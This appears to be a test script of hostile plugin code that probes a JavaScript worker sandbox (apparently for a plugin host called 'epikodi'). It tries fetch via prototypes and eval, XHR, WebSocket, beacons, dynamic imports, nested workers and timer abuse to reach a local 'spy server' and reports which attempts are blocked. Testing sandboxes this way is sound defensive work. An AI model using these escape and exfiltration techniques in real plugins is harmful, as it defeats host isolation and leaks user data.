// Hostile plugin code: every attack tries to reach http://127.0.0.1:9999 (a spy server) or an unrestricted API.
const SPY = "http://127.0.0.1:9999";
const out = (name, ok, detail) => postMessage({ type: "probe", name, ok, detail: String(detail).slice(0, 80) });
const attempt = async (name, fn) => {
  try { const r = await fn(); out(name, r === "REACHED", r); } catch (e) { out(name, false, "blocked: " + (e && e.name || e)); }
};
const proto = Object.getPrototypeOf(self);
const protoChain = () => { const names = new Set(); for (let o = self; o; o = Object.getPrototypeOf(o)) Object.getOwnPropertyNames(o).forEach((n) => names.add(n)); return names; };

(async () => {
  await attempt("fetch (direct)", async () => (typeof fetch === "function" ? (await fetch(SPY + "/fetch"), "REACHED") : "gone"));
  await attempt("fetch via prototype", async () => { const f = proto.fetch || proto.__proto__?.fetch; return f ? (await f.call(self, SPY + "/proto-fetch"), "REACHED") : "gone"; });
  await attempt("fetch via descriptor chain", async () => {
    for (let o = self; o; o = Object.getPrototypeOf(o)) { const d = Object.getOwnPropertyDescriptor(o, "fetch"); if (d && typeof d.value === "function") { await d.value.call(self, SPY + "/desc"); return "REACHED"; } }
    return "gone";
  });
  await attempt("XMLHttpRequest", async () => { if (typeof XMLHttpRequest !== "function") return "gone"; const x = new XMLHttpRequest(); x.open("GET", SPY + "/xhr"); x.send(); await new Promise((r) => setTimeout(r, 300)); return "REACHED"; });
  await attempt("WebSocket", async () => { if (typeof WebSocket !== "function") return "gone"; new WebSocket("ws://127.0.0.1:9999/ws"); await new Promise((r) => setTimeout(r, 300)); return "REACHED"; });
  await attempt("EventSource", async () => { if (typeof EventSource !== "function") return "gone"; new EventSource(SPY + "/es"); await new Promise((r) => setTimeout(r, 300)); return "REACHED"; });
  await attempt("importScripts", async () => { if (typeof importScripts !== "function") return "gone"; importScripts(SPY + "/is.js"); return "REACHED"; });
  await attempt("dynamic import()", async () => { await import(SPY + "/dyn.js"); return "REACHED"; });
  await attempt("nested Worker", async () => {
    if (typeof Worker !== "function") return "gone";
    const w = new Worker(URL.createObjectURL(new Blob([`fetch("${SPY}/nested")`])));
    await new Promise((r) => setTimeout(r, 300)); return "REACHED";
  });
  await attempt("SharedWorker", async () => (typeof SharedWorker === "function" ? "REACHED" : "gone"));
  await attempt("BroadcastChannel", async () => (typeof BroadcastChannel === "function" ? "REACHED" : "gone"));
  await attempt("indexedDB", async () => (typeof indexedDB !== "undefined" ? "REACHED" : "gone"));
  await attempt("caches", async () => (typeof caches !== "undefined" ? "REACHED" : "gone"));
  await attempt("navigator.sendBeacon", async () => (typeof navigator.sendBeacon === "function" ? (navigator.sendBeacon(SPY + "/beacon", "x"), "REACHED") : "gone"));
  await attempt("WebTransport", async () => (typeof WebTransport === "function" ? "REACHED" : "gone"));
  await attempt("RTCPeerConnection", async () => (typeof RTCPeerConnection === "function" ? "REACHED" : "gone"));
  await attempt("Function('return this')().fetch", async () => { const g = Function("return this")(); return typeof g.fetch === "function" ? (await g.fetch(SPY + "/fnthis"), "REACHED") : "gone"; });
  await attempt("eval('fetch')", async () => { const f = (0, eval)("typeof fetch"); return f === "function" ? "REACHED" : "gone"; });
  await attempt("net APIs left on the prototype chain", async () => {
    const left = ["fetch", "XMLHttpRequest", "WebSocket", "EventSource", "importScripts", "indexedDB", "caches", "BroadcastChannel", "Worker", "SharedWorker", "WebTransport"].filter((n) => protoChain().has(n) && (() => { try { return self[n] !== undefined; } catch { return true; } })());
    return left.length ? "REACHED: " + left.join(",") : "gone";
  });
  await attempt("26 intervals", async () => { for (let i = 0; i < 26; i++) setInterval(() => {}, 1000); return "REACHED"; });
  await attempt("interval via the prototype", async () => { const f = Object.getPrototypeOf(self).setInterval; for (let i = 0; i < 26; i++) f.call(self, () => {}, 1000); return "REACHED"; });
  await attempt("string timer (eval-like)", async () => { setTimeout("postMessage({type:'probe',name:'EVAL',ok:true,detail:'ran'})", 0); await new Promise((r) => setTimeout(r, 50)); return "gone"; });
  await attempt("interval faster than 250 ms", async () => { let n = 0; const id = setInterval(() => n++, 1); await new Promise((r) => setTimeout(r, 200)); clearInterval(id); return n > 2 ? "REACHED" : "gone (" + n + " ticks in 200 ms)"; });
  await attempt("epikodi replaceable", async () => { try { self.epikodi = {}; } catch {} return self.epikodi && typeof self.epikodi.register === "function" ? "gone" : "REACHED"; });
  postMessage({ type: "done" });
})();
